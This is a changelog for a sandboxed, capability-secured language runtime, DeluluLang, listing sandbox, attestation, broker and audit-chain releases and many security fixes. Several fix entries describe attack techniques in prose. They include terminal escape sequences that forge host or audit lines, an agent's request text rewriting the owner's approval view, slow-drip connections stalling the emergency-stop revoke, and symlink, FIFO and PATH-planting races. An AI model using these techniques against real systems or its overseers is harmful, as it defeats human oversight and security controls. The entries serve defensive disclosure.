- **A host and a guest of different versions refuse each other in words** — an external launcher's image
  must carry the host's `delulu` version.
- **CI:** every GitHub action on its Node-24 major; every Ubuntu runner pinned to `ubuntu-24.04`.
- **Security: wasmtime 47.0.4 → 48.0.3** (the 48 long-term-support line) for RUSTSEC-2026-0315 — a plugin
  using function references or exceptions could spend more fuel than it was granted — and RUSTSEC-2026-0316
  (the component model, which DeluluLang turns off). No behaviour changes (D-V2-67).
- **Security: wasmtime 48.0.3 → 48.0.5** (the same long-term-support line) for RUSTSEC-2026-0325, -0326 and -0327 —
  exceptions, GC and the component model, all three off in DeluluLang, so none was reachable — and `yoke-derive`
  0.8.3, yanked, → 0.8.4. No behaviour changes (D-V2-84).
- **An external launcher may declare an outer wall's syscall filter** (`delulu __guest --stdio-pipes
  --outer-syscall-filter`): inside a sandbox that forbids adding a filter — NVIDIA OpenShell's — the guest runs under
  that one and says so in its words ("an outer syscall filter, not its own"), at level 3, every property `unknown`.
  Only where its own filter is refused with EPERM and the kernel reports a filter in force; any other refusal, or no
  declaration, still fails closed; a guest the host starts itself never takes it (D-V2-83).
- **Docs: running the guest inside NVIDIA OpenShell** (`docs/DEPLOYMENT.md`) — the guest's policy (no network rule),
  and a launcher that reaches it over `ssh` through OpenShell's gateway: `openshell sandbox exec` starts a command only
  once its input ends, so it cannot carry the guest's channel (D-V2-85). Read green inside a real OpenShell sandbox.
- **Fixed (security, REPLY-HOLD-1): a client that never read its answer held the broker daemon** — and the e-stop's
  revoke behind it. The daemon serves one connection at a time; a same-user client could ask for a large answer
  (`guard pending` after a long `why`) and never read it. The whole reply is now owed within 5 s and each write within
  1 s, on Linux, macOS and Windows; past either the connection is dropped (D-V2-86).
- **Fixed: `hostile-agent` could never run with an external launcher, attested or not** — though its refusal (DL1408)
  named "an external launcher whose attester vouches for it" as a way out. A claim of the attester the run pinned that
  NAMES a property — `--guarantee egress_confinement:HOW`, or the name alone — now meets that property at level 3. The
  property's state stays `unknown` (DeluluLang measured none of the wall) and the claim is reported beside it,
  `sandbox.properties.<name>.attested = {attester, by}`; a property the attester does not name still refuses, and says
  so; a near-miss (another case, a hyphen) vouches for nothing. Nothing changes for a run the host measured (D-V2-87).
- **Fixed (security, ANSWER-HOLD-1): a sandboxed guest that stopped reading could hold its host for ever** — a jailed
  guest or a microVM on Linux, and a guest on macOS. One that asked for a large answer (a file's text) and then read
  nothing, or a little at a time, held the host with no limit to end it: a guest that is not reading spends no
  processor time. Every guest channel now has a write deadline, and each answer is owed whole within the channel's frame
  deadline (60 s); past it the run ends, saying the guest did not take the host's answer (D-V2-88).
- **New: an attestation can name the launcher its attester measured** (`launcher_blake3`, a
  `delulu-attestation-v2` statement; `delulu sandbox attest --measure-launcher FILE`). The host refuses such a statement,
  before the program is sent, unless the launcher it started has that BLAKE3 — and reports it as
  `sandbox.attestation.launcher_blake3`. A statement without it is v1, exactly as before (D-V2-89).
- **Fixed: a sandboxed guest on macOS had no memory ceiling.** macOS refuses the limit (`RLIMIT_DATA`) that gives one on
  Linux, so a guest allocating without end ran on until another ceiling stopped it. The host now reads the guest's peak
  memory every 5 ms, from outside it, and ends it at its budget (`--limits mem=`, 1 GiB by default): the run exits 1,
  `outcome.stopped_by` names `memory` with `observed_bytes`, and the report claims `memory ceiling (the host's sampler)`
  — so `resource_ceiling` is established on macOS too (D-V2-90).
- **Fixed: every sandboxed run on macOS printed a false alarm** — the guest's "not owner-only (mode 0755); this
  filesystem does not enforce POSIX permissions". The run's own directory was made with the default mode and the guest,
  which may write nothing but its socket, could not narrow it. The host now makes that directory its user's alone
  (0700), and refuses one already under its name rather than using it (RUNDIR-PERM-1, D-V2-91).
- **Changed: the default sandbox profile, `contained`, now requires egress, resource and host-loss confinement.** A
  sandboxed run whose boundary this host measured without one — a guest that could reach the network, had no memory or
  processor ceiling, or would outlive its host — is refused before the program is sent (DL1408, exit 2), naming what is
  missing. Every supported host gives a guest all three, so ordinary runs are unchanged; a Windows host that cannot
  make the guest's AppContainer, or a macOS host whose watcher cannot start, now refuses instead of running a weaker
  boundary. An external launcher's wall, which DeluluLang does not measure, is reported and not refused by it;
  `--sandbox-profile dev` requires nothing (D-V2-92).
- **Fixed (SILENT-QUEUE-1): clients that connected to the broker daemon and said nothing delayed every client behind
  them** — about five seconds each, the e-stop's revoke included. The daemon now reads each connection's request on a
  thread of its own and hands only whole requests to its one handler, so a silent connection costs the clients behind
  it nothing (at most 64 connections are being read, or waiting to hand a request over, at once; past that a connection
  is dropped at once, and its client fails closed) (D-V2-94).
- **The broker log says why it dropped a connection, in words** — "the client did not send its whole request within
  5 s", "sent nothing for a read deadline", "closed the connection before its request was whole", or that what it sent
  was not a request (quoted escaped) — where it printed the operating system's or the library's text (RW 4.39).
- **CI: a runner fetches every platform's crates before the suite.** The feature-accounting gate reads the whole
  resolved graph offline and had passed only while a warm cache held it; a new stable Rust emptied the cache and the
  nightly went red on every operating system (D-V2-84).
- **An attestation read before it was whole is refused as `incomplete`, in words that name the protocol.** The
  host reads the document the moment it exists, so an attester writes it whole — a temporary file, then a
  rename, as `delulu sandbox attest` does; one that writes in place was refused with a parser's "EOF while
  parsing". Still refused, still before the program is sent.
- **Security (a narrowing): a compiled program or a Contained plugin may no longer use the WebAssembly 3.0
  proposals** — GC, function references, exceptions, tail calls, multi-memory, stack switching, custom page
  sizes, wide arithmetic, shared-everything threads. DeluluLang's compiler emits none of them; wasmtime
  turned five on by default, and RUSTSEC-2026-0315 could reach a plugin's granted fuel through two. A module
  using one is refused before it runs. The WebAssembly 2.0 set ordinary toolchains emit still loads
  (D-V2-68).
- **Fixed (security, PS-E-04): an external launcher named by a bare word could be a file planted in the
  working directory.** `--sandbox-backend external:NAME` left the lookup to the operating system, whose
  `PATH` search honours `.` and empty entries (LAUNCHER-SPELL-1). The word is now resolved once, by
  DeluluLang — a path from the working directory, or a bare name in `PATH`'s absolute directories only —
  and on Windows no longer falls back to the application's or the system's directories: name the path.
- **An external run names its launcher by file and digest** — `sandbox.launcher_path` and
  `sandbox.launcher_blake3` (BLAKE3 of the bytes), in the report and the `sandbox-launch` audit record.
  **`--launcher-digest HEX`** pins it: any other file is never started — the run exits 1 in words, and a
  `sandbox-launcher` refusal is recorded. On Linux the file started is the very one hashed (a path swapped
  in between is not what runs); a launcher script's `$0` is then `/dev/fd/N` (D-V2-69).
- **Fixed (security): a program's own strings reached the operator's terminal as control sequences**
  (TERMINAL-TEXT-1). A pure program — no effect, no grant — could set the terminal's title, erase a line
  and print a forged host line, or (where the terminal honours OSC 52) set the clipboard, through an
  assertion's values, a path quoted in a refusal and its suggested `--grant`, a test's name, or a quoted
  source line — in a plain run and under `--sandbox` alike. Every control character but a line break or
  a tab, and the characters that reorder a line, are now shown escaped (`\u{1b}`) wherever `delulu` prints
  such text for a person; a quoted source line shows each as `?`. JSON output is unchanged (D-V2-70).
  And a line break in such a string no longer begins a line of its own: every line of a diagnostic's
  message after its first is indented (D-V2-72).
- **A sandboxed guest's standard error reaches you through the host, marked and escaped.** It was your
  terminal itself, so a guest that escaped its interpreter could write control sequences, or lines that
  read like the host's, straight onto it. Each line is now printed by the host, escaped and prefixed
  `guest:` (or `launcher:` for an external launcher, which carries its guest's output), cut at 1 MiB with a
  note (D-V2-71). A microVM guest's console is shown escaped too, a line at a time.
- **A sandboxed run's `sandbox-death` audit record names the words its guest confirmed its boundary with**
  (`guest_words`), so the chain — not only a report that can be discarded — says what the guest claimed to
  have applied to itself.
- **Fixed (security): a peer sending its message one byte at a time could hold a channel open for as long as
  it liked** (FRAME-DRIP-1). Each channel bounded each read, not each message: a local client dribbling its
  request to the broker daemon — which serves one connection at a time — held back every other custody
  operation, the operator's e-stop revoke among them; foreign code in a `--foreign-isolation process` worker
  held its host's call past the call's deadline; a sandboxed guest held its host. A message is now owed whole:
  a broker request within 5 s of its connection, a foreign call's reply within the call's deadline (DL1409 past
  it, as for a silent worker), a sandboxed guest's frame within 60 s of its first byte — the run then ends in
  words that say so (D-V2-73).
- **Fixed (security, PS-E-04 on Windows): an external launcher renamed over between its hash and its start was
  the file started** — the pin passed on the bytes hashed and another file ran under their name. Windows has no way
  to start the very descriptor hashed, so the host now holds the launcher open, sharing reads only, from the hash
  until the run ends: nobody can write, rename or delete it meanwhile. A launcher another process holds open for
  writing can no longer be hashed, and the run fails in words (D-V2-74).
- **Fixed: a broker daemon that accepted a connection and never answered hung the command that asked** — every
  operator command and every custody operation of a `--broker daemon` run, the e-stop's `grants revoke` among them
  (REQUEST-HANG-1). The answer is now owed within 15 s, and past it the command fails in words ("the broker accepted
  the request but did not answer within 15s") (D-V2-75).
- **Fixed (safety): the device dead-man's authority probe could be kept waiting by an answer sent one byte at a time**
  — its 1 s bound was on each read — so a process on the broker's socket could keep an arm moving after an e-stop
  that said "revoked" (PROBE-DRIP-1). The whole answer is now owed within the bound (D-V2-75).
- **Fixed: `delulu broker start` with a relative state directory** (`DELULU_STATE_DIR=st`, `--state-dir st`) started
  the daemon one level down, at `st/st`, reported "did not come up within 5s", and left it running with nothing to
  stop it (BROKER-RELDIR-1). The state directory is made absolute before the daemon is started.
- **Fixed (security): `delulu-registry serve` could be stalled by one idle connection and crashed by one number**
  (REGISTRY-BOUNDS-1). It served one connection at a time with no deadline, read lines with no cap, and allocated a
  body at whatever `Content-Length` said — `18446744073709551615` took it down. Each connection now has its own thread
  and bounds — 10 s a read, 60 s a request, 8 KiB a line, 64 headers, a 16 MiB body, 64 connections at once — and a
  request past them is answered 413, 431 or 400; requests are still handled one at a time (D-V2-76).
- **Fixed: a FIFO named like an audit day log hung `delulu audit verify`, `audit tail`, `audit query` and `broker start`**
  (AUDIT-FIFO-1). A day log is now read only if it is a regular file, and anything else is refused in words (D-V2-77).
- **The broker daemon's wire refuses bytes after a frame's value**, as the sandbox channel has since RW 4.32: one frame,
  one value, so one request has one spelling (RW 4.39).
- **New (PS-E-06): `delulu audit export --format ocsf`** — the audit chain as OCSF 1.8.0 events for a SIEM, one JSON
  line per record: a refusal, break-glass or bypassed Guard is a Detection Finding (2004), a grant or revocation User
  Access Management (3005), a sandboxed guest's launch and end Process Activity (1007) paired by the run's generation,
  anything else a Base Event (0). `--since SEQ`, `--out F`, `--device-name NAME`. **`delulu audit verify --ocsf F`**
  re-verifies an export from the file alone: every event carries its whole record and must be exactly the event that
  record maps to, and the records must chain — an edited or removed event fails (DL1405), and a removed last one is
  shown by comparing heads. A chain that does not verify is not exported. `scripts/ocsf-validate.py` checks an export
  against the published schema, fetched at run time (D-V2-78).
- **Fixed (security): `delulu audit tail`/`query` and `delulu guard pending` printed a program's or an agent's text raw**
  (AUDIT-TEXT-1). A leased program's file name, recorded as its use's target, set the investigator's terminal title,
  cleared the screen and could forge whole audit lines; an agent's `guard request --why` could erase its real request's
  line on the owner's screen and print a different request in its place. Every field of both listings is now shown
  escaped on one line; `--json` is unchanged and exact (D-V2-79). **`grants tree`, `grants list` and `grants inspect`
  likewise** (RW 4.42): a delegation's scopes and holder — the delegating party's strings — could clear the owner's
  screen, and a line break in a path forged a node line.
- **Fixed: `delulu lsp` panicked on a huge `Content-Length`, and `delulu mcp` held a request line of any length**
  (RW 4.39). The LSP reads what arrives rather than allocating what a header promised, and ends the session in words
  past 64 MiB a message or 8 KiB a header line; the MCP server answers a line past 16 MiB with an error naming the bound,
  without holding it, and serves what follows.
- **A capability use's audit record names its effect** (`{"op": "FsWrite"}`, `"Net"`, … in the record's payload slot),
  allowed or refused, and the OCSF export maps it: an allowed file use is File System Activity (1001, Read or Update, with
  the path), an allowed network use HTTP Activity (4002, Get, with the host). Records written before name no effect and
  stay Base Events; every chain still verifies (D-V2-80).
- **Fixed (security): a FIFO at the secret store's path hung `delulu secrets`, the broker's start and every secret
  operation of a running broker daemon — and, with a reader attached, `secrets set` would have written the store's
  secrets into it** (RW 4.38's remainder). The store is now read and written only if it is a regular file, and anything
  else is refused in words (D-V2-77's rule, shared with the audit chain).
- **Fixed: `delulu authority --grants` could under-report what a program reaches for** (SCOPE-HIDDEN-1). One literal
  scope of a kind silenced the placeholder for every other site of that kind: a second site that computed its scope,
  or minted through a `Root` under another name (a helper's parameter `r`), was dropped — so the list named
  `fs.read=./data` alone for a program that also reads `./secret`. The runtime still refused the unnamed path (DL0703);
  the list an operator reads before running unfamiliar code now carries the kind's placeholder (`fs.read=PATH`,
  `net=HOST`, `sensor=DEVICE`) beside the literals it can see. `requested_scopes` is unchanged: the literals written at
  `root`'s own sites (D-V2-81).
- **New (PS-E-05): `delulu sandbox policy <file> --format openshell`** — the policy an NVIDIA OpenShell sandbox should
  enforce around `delulu run`, written from the program's authority and the grants you pass (`--grant`, as `run` takes
  them; `--workdir` for the directory `delulu run` runs in inside the sandbox; `--binary`, `--run-as`). It never allows
  more than both: a grant the program cannot use is left out and named, one OpenShell cannot state (a special-use
  address, a device, code loading) refuses the export by name, the one HTTP method (`GET`) is written out, and what
  OpenShell does not model (the console, the clock, budgets, secrets — never a secret's value) is listed. `--json`
  accounts for every grant. OpenShell's own prover checks the export on a runner (`openshell.yml`, D-V2-82), and a
  real OpenShell sandbox enforces it there: the granted program runs inside it, and a file or host the export does not
  name is refused by OpenShell. Running the sandboxed GUEST inside OpenShell (an `external:` launcher) does not work
  yet — the guest's own syscall filter is refused there, and it stops before the program is sent.

### V2 PS-D-02: an external launcher's attester can vouch for the guest, 2026-09-28

- **`delulu run --sandbox --sandbox-backend external:CMD --require-attestation HEX`**: the run refuses to
  serve a guest unless the launcher's attester signed a statement over this run's fresh nonce with the
  pinned ed25519 key — checked before the program is sent, so a refused run never ran (exit 1, in words,
  and in the audit chain). The report carries `sandbox.attestation`: the attester's name and claims, as
  the attester's, beside `host_guarantees` and never merged into them; the level stays 3. Refused (exit 2)
  without `external:`, where the host measures the boundary itself (D-V2-48).
- **The attestation is read only from a regular file** (ATTEST-FIFO-1, found by the head chef's own
  adversarial reading the same day): a launcher that put a named pipe where the document goes held the
  host in a blocking `open` for ever, before any watchdog runs, and a link would have had the host read
  whatever it named. Both are refused at once, "not a regular file".
- **`delulu sandbox attest --key SEED --attester NAME --guarantee TEXT.. -- COMMAND..`**: a reference,
  software attester — it signs what its key's holder says, writes the document where the host asked, and
  becomes COMMAND. The document format and its signed bytes are in `DEPLOYMENT.md`.
- **`delulu` reads nothing after a bare `--`.** Those words belong to the command a verb runs, so
  `sandbox attest -- docker run -h HOST …` passes `-h` to `docker`, where `delulu` used to answer it with
  its own help.
- **Fixed: a hardware driver's signature could be checked on one file and another file started**
  (ADAPTER-SPELL-1). `--adapter-cmd drive` verified `./drive` — under the pinned key, if one was given —
  and then let the operating system start whatever `drive` came first on `PATH`. The name is now
  resolved once, by DeluluLang (a path from the working directory, a bare name on `PATH`), and that file
  is both verified and started; a name that resolves to nothing is refused rather than handed to the
  OS's own search. An interpreter-hosted driver's refusal now says to name its bytes with
  `--adapter-artifact` (D-V2-50).
- **Tests:** `actors_pingpong`'s parallel speed-up is now judged against a control measured on the same
  machine, so a CI runner that is busy is reported as busy rather than as a runtime that stopped running in
  parallel (D-V2-47).
- **The core calculus, `DELULU_CORE.md` v0.3** (D-V2-49, an entrenched document, under the owner's
  delegation): Progress is restated as **progress-or-fault** — a well-typed program is a value, takes a
  step, or faults, as `DL0904` does for a capability whose scope does not cover its argument — and the
  calculus gains the **higher-order primitive** (`map`, `fold` …) whose missing rule was C88. Paper only:
  nothing new is machine-checked, and the language itself does not change.

### V2 PS-D-01: an external launcher carries the sandbox (L3), 2026-09-28

- **`delulu run --sandbox --sandbox-backend external:CMD`**: a boundary DeluluLang does not build — Docker
  with gVisor, Kata, a cloud sandbox, `ssh` — runs the guest and carries its channel on standard input and
  output. The host still decides and performs every effect under your grants, lease and Guard. The run
  report says level 3, backend `external`, and **no host guarantee**: DeluluLang measured none of that
  boundary. It names the launcher's program and never its arguments. A Docker + gVisor recipe is in
  `DEPLOYMENT.md`, documented and not shipped (D-V2-46).
- **Fixed: under `--json`, a failed run could be reported as a usage error.** A command that failed without
  printing an envelope of its own got a fallback saying `"exit": 2, "kind": "usage"`, whatever it exited
  with; a sandboxed run stopped by a ceiling exits 1. The `error` object now carries the real exit code, and
  `kind` is `usage` only for 2 (JSON-EXIT-1, found by the Sonnet 5 Windows verifier).
- **Fixed: on Windows a sandboxed run's processor-time ceiling fired late** — a 3 s budget stopped at up to
  8.1 s, because Windows checks a job's time limit only now and then. The host now reads the job's own
  accounting every 100 ms and stops the guest at the budget (SANDBOX-CPU-LATE-1, same verifier).
- **Fixed: the audit chain's append lock could be taken from a writer that was only slow**, after five
  seconds, and both then wrote — leaving an untampered chain that `delulu audit verify` reports as
  truncated (AUDIT-LOCK-TAKEOVER-1, found by the `miri-slow` run). The lock is now the operating system's,
  released when its holder exits or dies; a writer that cannot get it in time records nothing and says so.

### V2 P7 (first half): NIST known-answer tests, parser fuzzing, Miri in budget, 2026-09-27

- **The NIST ACVP vectors are checked byte-exact** (`nist_kat.rs`): ML-DSA-65 keyGen, sigGen and sigVer and
  ML-KEM-768 keyGen and encaps/decaps, against NIST's own answer keys, with their provenance asserted. PQC
  stays `--unstable`: an independent audit of the crates is the other gate, and this project cannot do it.
- **Six `cargo-fuzz` targets under AddressSanitizer on every push** — the sandbox channel and, new, program
  source, manifests, a plugin's DIR, a lease token and the `--grant` parser; each property is also replayed
  by the ordinary suite on every commit.
- **The Miri-slow tests are shrunk under Miri only**, keeping every size that is itself a witness.
- **Fixed on macOS:** a unix socket in a granted directory is "not a regular file" there too (macOS answers
  `EOPNOTSUPP`, not `ENXIO`).
- **P5 closed:** the release workflow's dry run built, checked and installed all four targets and published
  nothing.

### V2 P5d: `Secret.verify` under a lease, and broker secrets stored while it runs, 2026-09-27

- **Fixed: `Secret.verify` under a lease returned a made-up `false`** (VERIFY-FABRICATED-1, found by the
  Sonnet 5 testers on Windows and Linux independently). A leased program's secrets are broker handles
  with no bytes in its process, and `verify` compared the handles — `false` even for equal secrets, with
  the Guard's `declassify` tier never asked. The broker now computes the bit where the bytes are: the
  lease must hold `Declassify` and both secrets, the Guard decides for each secret, the chain records it.
  A broker-held secret compared with a local one is refused in words instead of answered.
- **Fixed: a secret stored with `delulu secrets set` while the broker ran was invisible to it**
  (SECRETS-STALE-1) — refused as "not in the store" until a restart, which read as "`expose` under a lease
  never works". The broker re-reads its store before every secret operation.
- `grants delegate --secret NAME=VALUE` is refused (a lease names a secret the broker holds; values go in
  with `delulu secrets set`), and a secret the broker does not hold says how to store it.
- CI after P5c: a lease's resolved scope now meets a program path spelled from an 8.3 working directory
  (Windows runners); "broker unreachable" is said in words on Linux and macOS.

### V2 P5c: the Guard decides on the real path; sandbox stops are named, 2026-09-27

- **Security, fixed: a sealed directory could be reached by another name** (GUARD-ALIAS-1). The Guard
  and the broker decided on the path as the program spelled it, and the filesystem followed links: a link
  inside the grant aimed at a sealed directory, a Windows 8.3 short name, or another case read the sealed
  file under a lease, sandboxed or not. A file effect's path is now resolved ONCE; the broker and the
  Guard decide on that path and the effect opens exactly it, following no link. Grants delegated, Guard
  rules and Guard requests are stored in the same resolved spelling.
- **Fixed: a ceiling that stopped a sandboxed run was not named** (SANDBOX-STOP-1). The operator saw the
  runtime's own `memory allocation of N bytes failed` or "closed the channel without saying goodbye", the
  report had no `stopped_by`, and on Windows the exit (68, 9) disagreed with the report. A memory,
  processor-time or wall-clock stop under `--sandbox` or `--isolation microvm` is now named in words and in
  `outcome.stopped_by` (with how it was known), and the exit is 1, as the report says. (A microVM's
  memory stop is named from P5d: the guest caps its own data below the VM's memory, and a rebuilt guest
  image carries it.)
- **New: `--limits wall=SECONDS` under `--sandbox` and `--isolation microvm`** — refused before; now a
  host watchdog for a process guest, and the tighter of it and the VM's own ceiling for a microVM.
- **Fixed: the Guard told a retried use the principal's OLDEST decision** (GUARD-STALE-1): after a denial
  and a new request, a retry said "denied" instead of "pending", and a spent single-use permit brought the
  old denial back. The latest request now decides.

### V2 P5b: what the multi-OS agent pass found, 2026-09-27

- **Security, fixed: a Guard rule on a directory sealed only the directory entry** (GUARD-SCOPE-1,
  D-V2-43). `guard policy set "fs_read:/srv/app/secret" sealed` let a lease holder read
  `/srv/app/secret/key.pem`, sandboxed or not, and `…/secret/**` was accepted while matching nothing. A
  path rule now covers the path and everything beneath it (the grant vocabulary), a glob is refused when
  the rule is set, and case is folded on Windows and macOS.
- **Security, fixed: a file effect could be redirected between its check and its use** (FS-RACE-1). A
  link swapped into a granted directory after the scope check let `write_text` land outside the grant
  (81 of 150 runs in the agent's reproduction, on Linux, with and without `--sandbox`). Every file effect
  now opens the path the check approved one component at a time, following no link that appeared since.
- **Fixed: reading a FIFO in a granted directory hung for ever.** Only regular files are read or written;
  a FIFO, device or socket is refused, at once.
- **Fixed: the audit chain broke when a sandboxed run and the broker daemon both wrote it**
  (AUDIT-WRITERS-1): `audit verify` failed DL1405 on a chain nobody had touched. Every writer now appends
  under one lock and first catches up with the others.
- **New: a sandboxed program runs under a lease or the broker daemon** (REMAINING_WORK 4.20's remaining
  half). `run --sandbox --lease TOKEN` and `--broker daemon` were refused; the host now asks the broker
  about every operation the guest requests — revocation, expiry, the Guard's tiers and permits — the
  lease's budget narrows the guest's limits, and the run report names the node (`custody`).
- **Fixed: 36 commands printed a raw operating-system error** (`os error 5`, `Is a directory`) for a
  path they could not read; each says what is wrong in words now, and a test sweeps every command.
  `--grant fs.read` without a value says it needs one, and `--limits` names its units.

### V2 P5: the distribution, and a package that runs sandboxed, 2026-09-27

- **The release workflow** (`.github/workflows/release.yml`, ruling D-V2-42): the portable archive on
  Linux x86-64 and arm64, macOS arm64 and Windows x64, each checked to be its target, to name its commit,
  and INSTALLED the way `INSTALL.md` says. It publishes nothing unless the owner says so (D-NE-7): a dry
  run distributes nothing, a `v*` tag keeps and attests the archives, and a draft release needs the
  repository's `RELEASES` switch as well. A tag without its `CHANGELOG.md` section is refused.
- **`INSTALL.md` §1 is a tested path**: its `install-gate` block — verify, unpack, `PATH`, `new`, `test`,
  `authority --grants`, `run`, `run --sandbox` — is executed as written by `scripts/check-install.sh`.
- **The archive** carries the surface morphs beside `bin/` (found there by the binary, last) and the
  guided tour `examples/guide/`; `INSTALL.txt` names the sandbox and the morph commands.
- **`delulu --version --json`** names the `target` and the `commit` it was built from (`null` when not
  told; `-dirty` for an uncommitted tree).
- **Fixed: `delulu run <package> --sandbox`** failed with the raw OS error; a package now runs sandboxed
  exactly as it runs without the sandbox, and `sandbox policy <package>` and `atlas chain <package>`
  answer from the same flattened program.
- **Fixed: the manifest did not bind a sandboxed run.** A program whose `main` performs more than its
  `delulu.toml` declares was refused by `run` (DL0701) and ran under `run --sandbox`. Both refuse it now.
- **Fixed: a sandboxed program that did not check** was refused without its diagnostics; the host now
  prints them, and no guest is started.

### V2 P6: the documentation, consolidated, 2026-09-27

- **`HANDOFF.md` is a current briefing** (1,201 → 522 lines, D-V2-41): where things stand, the standing
  rules, what DeluluLang is, how to work here, and the project's memory. Its historical sections are
  kept verbatim, under their original numbers, in `docs/archive/v1/HANDOFF_HISTORY.md`.
- README's status and commands, and the Book's Chapters 9, 13 and 20, brought to V2's state.

### V2 PS-C: the microVM runs, 2026-09-27

- **P4b–e is complete** (CI `36261139018`, and the closure commit's `36262232077`, green on every job).
- **`delulu run <file> --isolation microvm` runs the program in a microVM (PS-C, D-V2-39)** on Linux
  x86_64 with KVM: the interpreter as PID 1 of its own kernel under Firecracker, with no network
  device, no filesystem device and no IP stack — one vsock channel to the host, which performs every
  effect with the same checks, audit records and run report as `--sandbox`. The report says
  `backend: microvm`, `level: 2`. It needs `/dev/kvm`, Firecracker (`DELULU_FIRECRACKER`, or on PATH)
  and a guest image (`DELULU_MICROVM_IMAGE`); anywhere one is missing it still refuses with DL1408,
  naming which. `--sandbox --isolation microvm` means the same; two boundaries on one command line are
  refused. Until the jailer is applied the VMM runs as your OS user, and the report lists
  `identity_separation` as a limitation.
- **`scripts/microvm/`** — `build-image.sh` builds the guest image from source (a 6.18 LTS kernel with
  vsock and nothing else, pinned by sha256; the static guest; a deterministic initramfs; a manifest),
  `check-reproducible.sh` builds it twice from clean and compares, `fetch-firecracker.sh` fetches the
  tested Firecracker (v1.17.0) and checks its sha256. No built kernel is distributed (D-NE-27).
- The launcher checks the image against its manifest **on the copy it boots**, refusing a mismatch
  before boot; runs the VMM under processor-time, memory and wall-clock ceilings, killed with its host;
  and removes each VM's directory on every path out — sweeping any a killed host left behind.
- `delulu sandbox probe` answers L2 from attempts that end in a real boot.
- **Stage 5 criterion 8 is met**, restated for a guest with no network device (`microvm_criterion8.rs`),
  and runs on a KVM runner in CI (the `microvm` job) with the lifecycle tests (`microvm_cli.rs`).
- The run report's `requested_level` is the level asked for (it was the constant 1).
- Fixed: the first-run language picker could capture the sandbox guest when its standard input was a
  terminal (found as PID 1 of the microVM).
- **Run as root, the microVM's monitor runs under Firecracker's jailer (PS-C-03b, D-V2-40)** — a uid of
  its own and a chroot per VM, and a reaper that ends the VM when its host dies (the jailer's `setuid`
  clears the death signal). Root without a jailer is refused, never run as root. Jails live under
  `/srv/delulu-jailer` (`DELULU_JAIL_BASE`), never on a `nodev` filesystem.
- **The L2 red team (PS-C-06)** — `scripts/microvm/redteam/`: a native probe booted on the image's own
  kernel, and five hostile guests (a console flood, garbage and oversized frames, other ports, silence),
  both run as gates on the KVM CI job. It found and fixed: the dial-in listener closed at the first
  accept; two channel errors in plain words ("the guest closed the channel without saying goodbye");
  and the launch record and run report now name the image booted, by hash.

### V2 P4b–e opens: the toolchain describes itself, 2026-09-26

- **PS-B is complete** (CI `36173241488` green on every job).
- **`delulu toolchain [--json]` (P4-02, D-V2-38)** — every command with the options its help documents, the ten effects, every `--grant` form with an example that parses, the primitive table, budgets and sandbox profiles, the isolation levels, the channel version, every diagnostic code and explanation topic — read from the binary's own tables, so it cannot describe a flag that does not exist.
- **`delulu schema [<name>] [--json] | validate <name> <file>` (P4-09)** — closed JSON Schemas for the envelope, diagnostics, repairs, the authority report, the Atlas, the sandbox object, the policy preview, the run report and the toolchain description, with a validator in the binary. Every emitter's real output is validated by the suite; an undescribed field fails it.
- **`delulu examples [--json]` (P4-10)** — the shipped single-file examples, embedded, each with the authority report `delulu authority` prints for it and a run line whose grants the suite proves sufficient by running it.
- The grant grammar (`GRANT_FORMS`), the explanation topics (`TOPICS`) and the isolation levels (`LEVELS`) are now tables bound to the code that parses or names them.
- **`delulu mcp` (P4-03, D-V2-38)** — a Model Context Protocol server on stdio: check, authority, why, explain, atlas, atlas queries, toolchain, schema, examples and the sandbox preview as tools (and the Survey and `doctor --check` inside the source tree). Read-only by construction: each tool is the CLI's own `--json` answer, an argument cannot become an option, and a test holds the tool table against every command that acts.
- **`delulu edit <file> --expect-hash H (--edits JSON | --node ID --with TEXT)` (P4-04/05)** — a checked edit for an agent that is not the only writer: refused, with the file's current hash, when the file no longer has the bytes the edit was computed against; byte ranges in the repair shape, or one function, type or actor member replaced by its Atlas id and formatted; the result is checked, and the answer names what the edit adds to what the program may do (`authority.widened`). `--dry-run`, `--if-checks`; a morph-stored file is refused. Described by `delulu schema edit`.
- The MCP server's read-only rule now classifies every command as read-only or acting, so a new command cannot become a tool unreviewed.
- **`delulu-survey diff <rev>` (P4-06)** — what a change breaks: the files git says changed since a revision (the working tree and untracked files included, or a range), the Survey node for each, the entrenched ones named with their owner, and the union of their impacts with every hop cited and traced to the file it came from. Also the MCP tool `survey_diff`.
- **The Guard, read-only, in the editor (P4-07)** — the language server answers `delulu.guardStatus` with exactly what `delulu guard status --json` prints, and the VS Code extension shows it (*Show Guard status*). Hovering a function now shows what its body performs beside the row it declares when the two differ, naming the DL0501/DL0502 difference.
- **`delulu atlas chain` (P4-11)** — the Atlas's V2 chain: program → authority → effects → capabilities → sandbox policy → resources → plugins → actors → devices → execution boundary, one view joined from the Atlas and the sandbox derivation (the same policy hash as `delulu sandbox policy`, and whether `--sandbox` would carry the program). Also the MCP tool `atlas_chain` and `delulu schema chain`.
- **The Atlas now shows devices and plugin hosts** — actuators, sensors, compute devices and plugin hosts are resource nodes, and a resource carries the scopes its code names (`requested_scopes`). Additive to `atlas/1`: no existing id changed.
- **The AI usability benchmark (P4-08)** — `delulu-measure ai-usability prepare|score`: five knowledge conditions, seven measures, generated tasks, a wrapper that confines a model to its condition and records every attempt, negative controls on every scoring, and a replayable record in `measurements/ai-usability/`. Its first result, a pilot, is published whatever it says.
- **`main` must take the `Root` or nothing** — `fn main(r: Cap[FsRead])`, `fn main(n: Int)` and `fn main(root: Root, n: Int)` used to check clean and then fault at run time as a "checker bug" (DL0907); they are now refused at check time (DL0401, DL0403). Found by the benchmark. No program that ran before is affected.
- The Agent Skill now states `main`'s signature and the standard functions a first program needs — both measured gaps.

### V2 PS-B-03b and PS-B-04: a Linux guest as a stranger, and a faster Windows channel, 2026-09-25

- **PS-B-03b (D-V2-37)** — on Linux, where the host allows user namespaces, a `run --sandbox` guest runs as a per-run subordinate uid in its own user namespace with no supplementary groups or capabilities: none of the files only the operator's account may read, the state directory included (T14, measured with a control, falsified twice). No runtime copy: the binary is executed through a descriptor and the channel is an inherited socket. Where the host forbids it (Ubuntu 23.10+'s AppArmor default) the guest runs as the operator, the run says why, and `doctor` repeats the reason. `DEPLOYMENT.md` gives the one sysctl an operator may choose to lift. REMAINING_WORK 4.21 closed.
